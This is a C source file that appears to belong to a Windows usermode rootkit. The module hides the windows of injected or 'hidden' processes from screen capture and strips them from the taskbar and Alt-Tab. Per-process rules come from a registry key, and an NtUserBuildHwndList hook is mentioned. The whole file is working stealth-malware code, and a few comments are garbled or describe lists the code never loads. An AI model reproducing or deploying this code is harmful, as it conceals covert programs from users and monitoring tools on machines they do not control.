#include "ctmindef.h"
#include "ctdef.h"
#include "ctwin.h"
#include "Config.h"
#include "Rootkit.h"
#include "Hooks.h"
#include "WindowAffinity.h"
#include <Shlwapi.h>

//  %TEMP%\curtain-wa.log
// #define CT_DEBUG_AFFINITY

static VOID WALog(LPCWSTR format, ...)
{
#ifdef CT_DEBUG_AFFINITY
	WCHAR path[MAX_PATH + 1];
	WCHAR line[512];
	DWORD length = 0;
	HANDLE file;
	va_list args;

	if (!GetTempPathW(MAX_PATH, path)) return;
	StrCatW(path, L"curtain-wa.log");

	va_start(args, format);
	wvnsprintfW(line, 512, format, args);
	va_end(args);

	file = CreateFileW(path, FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	if (file == INVALID_HANDLE_VALUE) return;
	WriteFile(file, line, (DWORD)(lstrlenW(line) * sizeof(WCHAR)), &length, NULL);
	WriteFile(file, L"\r\n", 2 * sizeof(WCHAR), &length, NULL);
	CloseHandle(file);
#else
	UNREFERENCED_PARAMETER(format);
#endif
}

// Configuration values on HKEY_LOCAL_MACHINE\SOFTWARE\$7cconfig:
//
//   hidecapture : REG_DWORD
//                 0 = off
//                 1 = only windows of processes that are hidden anyway (default)
//                 2 = every window of every injected process
//
//   hidetaskbar : REG_DWORD
//                 0 = off (default)
//                 1 = additionally flip WS_EX_TOOLWINDOW / clear WS_EX_APPWINDOW
//
//   capture     : subkey, one value per process name that must always be excluded
//   nocapture   : subkey, one value per process name that must never be excluded
//
// The per-process subkeys win over the global mode, so a single row in the console can be
// decided independently of every other row and independently of the hiding decision.
//
// The taskbar flag is redundant with the NtUserBuildHwndList filter for the common case.
// It only helps when a window list is obtained without that hook (e.g. by a process that
// was not injected). It is off by default and is not the main mechanism.

#define CACHE_LIFETIME 1000
#define MAX_OVERRIDE_NAMES 128

static DWORD captureMode;
static DWORD taskbarMode;
static DWORD cacheTick;
static BOOL cacheValid;
static DWORD features = CT_FEATURE_ALL;

// TRUE once this process changed a window (affinity or taskbar style). While it is set, the
// maintenance thread keeps running so that turning a rule off still reverts what was applied.
static BOOL windowStateApplied;

VOID SetWindowAffinityFeatures(DWORD featureMask)
{
	features = featureMask ? (featureMask & CT_FEATURE_ALL) : CT_FEATURE_ALL;
}

static WCHAR captureNames[MAX_OVERRIDE_NAMES][MAX_PATH + 1];
static WCHAR noCaptureNames[MAX_OVERRIDE_NAMES][MAX_PATH + 1];
static WCHAR taskbarNames[MAX_OVERRIDE_NAMES][MAX_PATH + 1];
static DWORD taskbarNameCount;
static DWORD captureNameCount;
static DWORD noCaptureNameCount;

static DWORD ReadConfigDword(LPCWSTR valueName, DWORD defaultValue)
{
	HKEY key;
	DWORD value = defaultValue;
	DWORD size = sizeof(value);
	DWORD type = 0;

	if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", 0, KEY_QUERY_VALUE | KEY_WOW64_64KEY, &key) == ERROR_SUCCESS)
	{
		if (RegQueryValueExW(key, valueName, NULL, &type, (LPBYTE)&value, &size) != ERROR_SUCCESS || type != REG_DWORD)
		{
			value = defaultValue;
		}

		RegCloseKey(key);
	}

	return value;
}
static BOOL IsNameInList(LPCWSTR name, const WCHAR (*list)[MAX_PATH + 1], DWORD count)
{
	for (DWORD i = 0; i < count; i++)
	{
		if (!lstrcmpiW(name, list[i])) return TRUE;
	}

	return FALSE;
}
static DWORD LoadNameList(LPCWSTR subKeyName, WCHAR (*target)[MAX_PATH + 1], DWORD capacity)
{
	HKEY key;
	HKEY subKey;
	DWORD count = 0;

	if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", 0, KEY_READ | KEY_WOW64_64KEY, &key) != ERROR_SUCCESS) return 0;

	if (RegOpenKeyExW(key, subKeyName, 0, KEY_READ, &subKey) == ERROR_SUCCESS)
	{
		DWORD index = 0;
		WCHAR valueName[MAX_PATH + 1];
		DWORD valueNameLength;
		WCHAR valueData[MAX_PATH + 1];

		while (count < capacity && index < 4096)
		{
			valueNameLength = MAX_PATH;
			valueName[0] = L'\0';
			valueData[0] = L'\0';

			DWORD valueSize = MAX_PATH * sizeof(WCHAR);
			DWORD valueType = 0;

			//  REG_SZ **** ctconfig.c  LoadStringListFromRegistryKey 
			if (RegEnumValueW(subKey, index, valueName, &valueNameLength, NULL, &valueType, (LPBYTE)valueData, &valueSize) != ERROR_SUCCESS) break;

			valueData[MAX_PATH] = L'\0';

			if (valueType == REG_SZ && valueSize >= sizeof(WCHAR) && valueData[0] != L'\0')
			{
				StrCpyNW(target[count], valueData, MAX_PATH + 1);
				count++;
			}

			index++;
		}

		RegCloseKey(subKey);
	}

	RegCloseKey(key);
	return count;
}

VOID RefreshWindowAffinityConfig()
{
	DWORD now = GetTickCount();

	if (cacheValid && now - cacheTick < CACHE_LIFETIME) return;

	cacheTick = now;
	cacheValid = TRUE;

	// Pause: stop applying, and let the normal maintenance path revert what was applied.
	if (ReadConfigDword(L"pause", 0) != 0)
	{
		captureMode = 0;
		taskbarMode = 0;
		taskbarNameCount = 0;
		return;
	}

	captureMode = ReadConfigDword(L"hidecapture", 0);
	taskbarMode = ReadConfigDword(L"hidetaskbar", 0);

	if (captureMode > 2) captureMode = 1;
	if (taskbarMode > 1) taskbarMode = 0;

	taskbarNameCount = LoadNameList(L"taskbar", taskbarNames, MAX_OVERRIDE_NAMES);



}

static BOOL ShouldHideFromCapture(DWORD processId)
{
	// Only this process matters. The name comes from the shared cache, so this is a memcpy instead of
	// an OpenProcess + GetProcessImageFileNameW per window.
	WCHAR processName[MAX_PATH + 1];

	if (!GetCachedProcessName(processId, processName, MAX_PATH)) return FALSE;
	if (processName[0] == L'\0') return FALSE;

	// A per-process decision always wins over the global mode.
	{
		if (IsNameForcedCapture(processName)) return TRUE;
		if (IsNameForceNoCapture(processName)) return FALSE;
	}
	if (captureMode == 0) return FALSE;
	if (captureMode == 2) return TRUE;

	// Mode 1 reuses the existing hiding decision.
	return IsProcessIdHidden(processId) || IsProcessNameHidden(processName) || HasPrefix(processName);
}

VOID ApplyWindowAffinity(HWND hwnd)
{
	// CT_FEATURE_HIDE_CAPTURE was not requested for this process: stay completely passive.
	if (!(features & CT_FEATURE_HIDE_CAPTURE)) return;

	// hidetaskbar / hidecapture live in this module cache, not in the ct config object.
	// Refresh on every apply, otherwise turning the mode off never takes effect.
	RefreshWindowAffinityConfig();

	DWORD processId = 0;
	DWORD affinity = 0;
	LONG_PTR style;

	if (!hwnd || !IsWindowVisible(hwnd)) return;
	if (!GetWindowThreadProcessId(hwnd, &processId) || processId != GetCurrentProcessId()) return;
	BOOL hideCapture = ShouldHideFromCapture(processId);

	if (hideCapture)
	{
		if (!(GetWindowDisplayAffinity(hwnd, &affinity) && affinity == WDA_EXCLUDEFROMCAPTURE))
		{
			SetWindowDisplayAffinity(hwnd, WDA_EXCLUDEFROMCAPTURE);

			// Remember that *we* set it, so unloading only reverts what we did.
			SetPropW(hwnd, L"ctCaptureAffinity", (HANDLE)1);
			windowStateApplied = TRUE;
		}
	}
	else
	{
		if (GetWindowDisplayAffinity(hwnd, &affinity) && affinity == WDA_EXCLUDEFROMCAPTURE)
		{
			SetWindowDisplayAffinity(hwnd, WDA_NONE);
			RemovePropW(hwnd, L"ctCaptureAffinity");
		}
	}

	// Taskbar / Alt-Tab removal is independent from capture exclusion, and it is reversible:
	// effective when the global switch is on, or when this process is listed in "taskbar".
	// the original extended style is remembered on the window itself, so turning the mode off
	// (or detaching the rootkit) restores the taskbar entry.
	WCHAR ownName[MAX_PATH + 1];
	ownName[0] = L'\0';
	GetCachedProcessName(processId, ownName, MAX_PATH);

	BOOL wantTaskbarHide = taskbarMode || IsNameInList(ownName, taskbarNames, taskbarNameCount);

	if (wantTaskbarHide)
	{
		style = GetWindowLongPtrW(hwnd, GWL_EXSTYLE);

		if ((style & WS_EX_APPWINDOW) || !(style & WS_EX_TOOLWINDOW))
		{
			if (!GetPropW(hwnd, L"ctTaskbarStyle"))
			{
				SetPropW(hwnd, L"ctTaskbarStyle", (HANDLE)(LONG_PTR)style);
			}

			style &= ~WS_EX_APPWINDOW;
			style |= WS_EX_TOOLWINDOW;

			SetWindowLongPtrW(hwnd, GWL_EXSTYLE, style);
			SetWindowPos(hwnd, NULL, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE | SWP_NOZORDER | SWP_FRAMECHANGED);
			windowStateApplied = TRUE;
		}
	}
	else
	{
		HANDLE original = GetPropW(hwnd, L"ctTaskbarStyle");

		if (original)
		{
			SetWindowLongPtrW(hwnd, GWL_EXSTYLE, (LONG_PTR)original);
			SetWindowPos(hwnd, NULL, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE | SWP_NOZORDER | SWP_FRAMECHANGED);
			RemovePropW(hwnd, L"ctTaskbarStyle");
		}
	}
}

VOID MaintainWindowAffinity()
{
	// Only processes that were injected for the window features maintain window state.
	if (!(features & CT_FEATURE_HIDE_CAPTURE)) return;

	// Always enumerate this process' own windows: reverting a previously applied style must not
	// depend on "a rule is still active". Enumerating a handful of own windows every few seconds is
	// cheap, but doing it in a process that never touched a window and has no window rule is pure
	// overhead, so that case is skipped.
	RefreshWindowAffinityConfig();

	if (!windowStateApplied && captureMode == 0 && taskbarMode == 0 && taskbarNameCount == 0 && !HasWindowOverrides()) return;

	// EnumWindows must not be used here: it goes through the NtUserBuildHwndList hook,
	// which removes the windows of this very process when the process is hidden.
	EnumerateOwnWindows(ApplyWindowAffinity);
}

static VOID RestoreWindow(HWND hwnd)
{
	if (!hwnd) return;

	// Taskbar / Alt-Tab: put the extended style back exactly as we found it.
	HANDLE original = GetPropW(hwnd, L"ctTaskbarStyle");

	if (original)
	{
		SetWindowLongPtrW(hwnd, GWL_EXSTYLE, (LONG_PTR)original);
		SetWindowPos(hwnd, NULL, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE | SWP_NOZORDER | SWP_FRAMECHANGED);
		RemovePropW(hwnd, L"ctTaskbarStyle");
	}

	// Capture exclusion: only clear the windows we marked ourselves.
	if (GetPropW(hwnd, L"ctCaptureAffinity"))
	{
		DWORD affinity = 0;

		if (GetWindowDisplayAffinity(hwnd, &affinity) && affinity == WDA_EXCLUDEFROMCAPTURE)
		{
			SetWindowDisplayAffinity(hwnd, WDA_NONE);
		}

		RemovePropW(hwnd, L"ctCaptureAffinity");
	}
}

VOID RestoreWindowState()
{
	// Called right before the hooks are detached: everything this module changed on the windows of
	// the current process (taskbar style, capture exclusion) goes back to its original value, so
	// unloading leaves no trace in the UI of other programs.
	EnumerateOwnWindows(RestoreWindow);
	windowStateApplied = FALSE;
}
